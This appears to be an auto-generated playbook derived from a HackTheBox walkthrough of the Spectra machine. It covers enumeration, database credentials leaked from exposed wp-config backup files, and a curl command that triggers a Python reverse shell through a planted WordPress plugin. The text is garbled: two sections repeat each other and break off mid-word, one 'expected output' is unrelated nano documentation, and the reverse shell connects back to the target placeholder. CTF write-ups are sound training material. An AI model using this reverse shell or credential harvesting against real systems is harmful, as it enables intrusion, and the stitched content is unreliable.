# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F53A6628ECF164DF`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Spectra/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Spectra/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, enumerate the ports and services 22/tcp ssh 80/tcp http nginx 1.17.4 3306/tcp mysql MySQL (unauthorized) 2, check the pages and services port 80 (http), it is powered by WordPress 5.4.2 and this service is separated into 2 part \test and \main.separate We can find http://spectra.htb/main/wp-login.php from \main but we don't have any credients. Let's check \testing, then it would redirect to \testing\index.php But if we just check \testing, we would get the File Directory Then we can just check some interesting files. \wp-config.php and \wp-config.php.save would be useful. Then we get the database credit devtest:devteam01 Let's try to connect to the database, but very sadly we could not connect it even through we have the credit. Let's come to the page of website, we can guess # Author: administrator Let's try this username, but devtest:devteam01 is not correct but administrator:devtea

## Concept

1, enumerate the ports and services 22/tcp ssh 80/tcp http nginx 1.17.4 3306/tcp mysql MySQL (unauthorized) 2, check the pages and services port 80 (http), it is powered by WordPress 5.4.2 and this service is separated into 2 part \test and \main.separate We can find http://spectra.htb/main/wp-login.php from \main but we don't have any credients. Let's check \testing, then it would redirect to \testing\index.php But if we just check \testing, we would get the File Directory Then we can just check some interesting files. \wp-config.php and \wp-config.php.save would be useful. Then we get the database credit devtest:devteam01 Let's try to connect to the database, but very sadly we could not connect it even through we have the credit. Let's come to the page of website, we can guess # Author: administrator Let's try this username, but devtest:devteam01 is not correct but administrator:devtea

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
mysql -h {target_ip}

ERROR 2002 (HY000): Received error packet before completion of TLS handshake. The authenticity of the following error cannot be verified: 1130 - Host '{target_ip}' is not allowed to connect to this MySQL server
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** In some cases nano will try to dump the buffer into an emergency file. This will happen mainly if nano receives a SIGHUP or SIGTERM or runs out of memory. It will write the buffer into a file named nano.save if the buffer didn’t have a name already, or will add a “.save” suffix to the current filename. If an emergency file with that name already exists in the current directory, it will add “.save” plus a number (e.g. “.save.1”) to the current filename in order to make it unique. In multibuffer mode, nano will write all the open buffers to their respective emergency files.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```text
// ** MySQL settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define( 'DB_NAME', 'dev' );
/** MySQL database username */
define( 'DB_USER', 'devtest' );
/** MySQL database password */
define( 'DB_PASSWORD', 'devteam01' );
/** MySQL hostname */
define( 'DB_HOST', 'localhost' );
/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );
/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
# Plugins
WordPress 5.4.2:
**Akismet Anti-Spam** Version 4.1.5
**Hello Dolly** Version 1.7.2

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl http://spectra.htb/main/wp-content/plugins/wither/wither.php --data-urlencode "0xdf=python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
define( 'DB_NAME', 'dev' );

/** MySQL database username */
define( 'DB_USER', 'dev' );

/** MySQL database password */
define( 'DB_PASSWORD', 'development01' );

/** MySQL hostname */
define( 'DB_HOST', 'localhost' );

/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );

/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Spectra/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Spectra/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
